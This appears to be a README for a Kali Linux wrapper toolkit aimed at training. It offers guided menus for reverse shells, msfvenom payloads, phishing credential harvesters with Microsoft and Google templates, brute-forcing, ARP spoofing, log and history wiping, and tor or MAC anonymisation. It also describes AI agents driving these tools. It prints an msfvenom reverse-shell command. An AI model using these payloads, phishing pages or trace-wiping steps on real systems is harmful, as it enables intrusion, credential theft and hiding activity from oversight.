# KALI: 0xBADACTOR EDITION

### the easy-to-use hacking toolkit plugged into Kali Linux — made by ShedLabs · @thesecurityshed



Kali ships with 600+ tools and zero hand-holding. The Lab Toolkit is a guided
terminal layer on top of it: **one command, a clickable menu, 27 missions** —
you pick what you want to do, answer one or two questions, and the lab wires up
everything (listeners, ports, wordlists, servers, proxies) while telling you
*what it did, why, and what to do next*.

No memorising flag soup. No fifteen-step setup rituals. No guessing.

---

## The problem it solves

A real example. To fire a reverse shell the "raw Kali" way you need:

```bash
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=<your-ip> LPORT=4444 -f elf > payload.elf
# then open msfconsole, use exploit/multi/handler, set payload, set LHOST,
# set LPORT, set ExitOnSession, run... and only THEN the victim-side step.
```

The lab way:

```
lab menu
→ 18 · PAYLOAD BUILDER
→ payload type: reverse shell        → your IP: 192.168.1.50
→ port: 4444
→ done. payload.elf built, handler listening, instructions printed.
```

Same result, four questions, no flag recall. That's the whole point of the lab:
**the tool is still doing the real work — the lab just stops you from having to
remember how to drive it.**

---

## Install (any fresh Kali)

```bash
git clone <your-repo-url> lab-release && cd lab-release
chmod +x install.sh
./install.sh
```

That's it. The installer:

- detects your OS (Kali / Debian / Ubuntu)
- installs missing dependencies (`dialog figlet xclip tmux xterm curl`)
- installs the lab scripts to `~/bin`
- installs the configs: `~/.tmux.conf`, `~/.Xresources`, `~/.dialogrc`
  (existing files are backed up to `~/.lab-backup-<timestamp>` first)
- asks a few defaults on first run (interfaces, target) → `~/.lab_config`
- adds a **LAB MENU** launcher to your desktop
- prints how to start

Then:

```bash
lab menu          # the guided menu
```

Other flags: `./install.sh --dry-run` (show, don't touch) and
`./install.sh --uninstall` (clean removal).

---

## What you get

### 🎯 `lab menu` — the guided mission launcher

A clickable, bottom-docked menu (mouse or arrow keys). 27 options:

| # | Mission | What it does |
|---|---------|--------------|
| 1 | Metasploit — reverse-shell listener | starts `exploit/multi/handler` wired to your IP/port |
| 2 | Metasploit — port scan | runs an MSF TCP scan against a target, shows open ports |
| 3 | Wifite — Wi-Fi attack | guided wifite run (monitor mode, capture, crack) |
| 4 | Phishing — credential harvester | spins up a local harvest page + listener, logs creds locally |
| 5 | Aircrack — handshake capture | monitor-mode capture → aircrack-ng against a wordlist |
| 6 | Hydra — brute-force a login | guided hydra (form or service) with a target + wordlist |
| 7 | SQLMap — injection test | guided sqlmap against a URL (safe default risk levels) |
| 8 | Gobuster — directory hunt | web directory brute-force with a wordlist |
| 9 | Netcat — listener | `nc -lvnp` on the port of your choice |
| 10 | **CLEAN TRACES** | wipes shell history + session logs |
| 11 | **PROXIES** | tor / proxychains / Firefox-through-tor / MAC shuffle / IP check |
| 12 | **CONFIG** | defaults, interfaces, tx power boost, reset |
| 13 | NMAP — port scan | guided nmap (syn/connect/UDP/version/scripts/A) |
| 14 | TSHARK — packet capture | capture on an interface with a save file |
| 15 | JOHN / HASHCAT | crack a hash with the right mode picked for you |
| 16 | NIKTO — web server scan | scans a target host for known issues |
| 17 | PHISHING TEMPLATES | ready-made microsoft/google/wifi-portal pages + clone server |
| 18 | PAYLOAD BUILDER | msfvenom guided — pick payload/IP/port, output + handler |
| 19 | TOOL INSTALLER | search + install tools from the repos |
| 20 | WORDLIST BUILDER | build targeted lists (passwords, usernames, dirs) |
| 21 | TUNNELS | SSH local/remote forwards, SOCKS proxy, **scan via SSH**, **scan via tor** |
| 22 | BETTERCAP | ARP spoof + sniff on your network |
| 23 | HACK A DEVICE | payload + listener in one guided flow |
| 24 | CLONE A SITE | pull any page and serve it as a template |
| 25 | **BACK TO NORMAL** | kill listeners/tunnels/servers, stop tor, restore proxychains + Firefox prefs + MAC |
| 26 | WATCH ME WORK | opens the OPS window (see below) |
| 27 | HERMES CHAT | terminal link to an AI assistant (see below) |

Every mission prints a short **"what it did / why / what's next"** recap when it
finishes, so you're learning the tool, not just clicking it.

### 🖱️ Right-click menu in *any* terminal

tmux mouse mode is on. **Right-click any pane** → the LAB quick menu:
`LAB MENU · LAB STATUS · CLEAN processes · BOOST TX POWER · BACK TO NORMAL ·
WATCH ME WORK`. Click an item, done. No typing.

### 📋 Copy-paste that actually works

- **drag to select → release → it's on your clipboard** (tmux copy-pipe)
- plain xterms: select = copy, **middle-click = paste**
- `xclip` handles the clipboard plumbing

### 👁️ The OPS window — watch the agent work

The lab was built to be filmed and to be *visible*. `ops-ensure` opens a styled
OPS terminal that stamps `[AGENT CONNECTED]` / `[AGENT DISCONNECTED]`, and any
remote agent work can be routed through `ops_run "<command>"` so every command
types itself out live on screen. `WATCH ME WORK` (menu 26) opens it.

### 🤖 AI ASSISTANT — a local Kali-AI clone (`lab-ai`)

A free, local clone of OffSec's Kali AI — no account, no cloud, no caps.
Each install runs **its own Ollama brain** (no central server). It answers
beginner questions, knows the whole menu, and can **run the safe tools itself**
(scan localhost, check interfaces, crack a hash you give it — allowlisted + loopback-only).
First boot: `lab-ai --setup` installs Ollama + pulls your model size.

### 🤖 HERMES CHAT — talk to an AI from the terminal

`lab-chat` is a terminal chat client (SECURITY SHED branded) that talks to an
OpenAI-compatible endpoint (default `127.0.0.1:8645`, easily re-pointed).
Type `you ▸`, get `hermes ▸` replies — no browser, no phone, camera-ready.
Menu 27 opens it; `/exit` leaves. The full wiring — the reverse
tunnel, the proxy, the MCP route where an agent drives the lab as tools, and
**every account you need and who it's with** — lives in
[`docs/AI-CONNECTION.md`](docs/AI-CONNECTION.md).

### 🎨 The branding

`lab-logo` prints the SECURITY SHED wordmark (white/purple ASCII, the mural
palette) with the `SMARTER THAN THE LOCK` tagline. It's used by the chat
window, the OPS window, and the install banner. The `.dialogrc` kills dialog's
default blue box for a black/green/white lab theme.

### 🧹 The reset button

The lab will happily start listeners, change your MAC, route Firefox through
tor and leave a web server running. **25 · BACK TO NORMAL** undoes all of it in
one click — listeners killed, tunnels closed, tor stopped, proxychains
restored, Firefox prefs cleared, MAC back to the original. Safe to hammer.

### 🕶️ The honest proxy story

The PROXIES menu is deliberately honest about what tor does and doesn't do:

- starting the tor daemon alone routes **nothing** — only
  `proxychains4 <command>` (or a SOCKS-aware app) actually routes
- the menu's **CHECK** option shows your real IP vs your tor exit IP
  (`api.ipify.org` — ifconfig.me blocks tor exits)
- nmap through proxychains works as `-sT -Pn -n` only (raw sockets don't proxy)
- SSH tunnels are offered as the quieter alternative

No fake-anonymous promises. That's the point of the lab.

---

## How it makes Kali easy — the five big wins

1. **No flag recall.** Every tool is fronted by prompts that build the command
   for you — and print the command so you learn it by seeing it.
2. **No setup rituals.** Listeners, servers, wordlists, monitor mode: the lab
   starts them, and BACK TO NORMAL cleans them.
3. **One interface.** Everything lives in the same clickable menu — missions,
   config, proxies, cleanup, helpers. Muscle memory in an afternoon.
4. **Visible learning.** The commands run on screen, the recaps explain them,
   and the OPS window can show an agent doing the same things live.
5. **Safe by default.** Targets default to `127.0.0.1`, demoes are built for
   your own lab network, and the ethics line is in the installer's face.

---

## Configuration

First run writes `~/.lab_config`:

```bash
IFACE=wlan0      # client interface
MON=wlan1        # monitor interface
TARGET=127.0.0.1 # default target
```

Change any time from the menu (12 · CONFIG).

---

## Layout

```
~/bin/lab          the entry point — `lab menu`, `lab status`
~/bin/lab-menu     the 27-mission guided wizard
~/bin/lab-lock     guardian: keeps your tmux sessions alive
~/bin/lab-chat     the terminal AI chat client
~/bin/lab-logo     SECURITY SHED wordmark
~/bin/ops-ensure   OPS window + agent connect/disconnect stamps
~/bin/ops_run      run a command visibly in the OPS window
~/.tmux.conf       mouse mode, right-click menu, status bar
~/.Xresources      select-to-clipboard, middle-click paste
~/.dialogrc        the black/green dialog theme
~/.lab_config      your defaults
```

---

## Troubleshooting

- **Right-click menu doesn't pop** — you're not in tmux, or tmux needs the conf
  reloaded: `tmux source-file ~/.tmux.conf`
- **Menu covers the screen** — it's bottom-docked and size-aware; shrink the
  window and it shrinks with it
- **xclip errors in tmux panes** — the copy bindings carry the X env; if you
  launched tmux from a non-X session, restart it from your terminal
- **dialog looks blue** — the theme lives in `~/.dialogrc`; deleting the file
  returns you to the default look
- **tor "doesn't seem to do anything"** — correct. read the proxy section above.

---

## Ethics — read this once

The Lab Toolkit exists for one reason: **learning to defend.** Point it at your
own machines, your lab VMs, your home network, and sanctioned practice targets
(TryHackMe, HackTheBox, your own gear). The tools are the same ones used in
real attacks — running them against systems you don't own is illegal in most
places and it's not what this project is for.

> **defence first. smart as a lock, smarter than the lock.**

---

## License

MIT — use it, change it, learn from it. Credit ShedLabs / @thesecurityshed if
it earns you anything.

Made with the lab, in the lab. 🎬
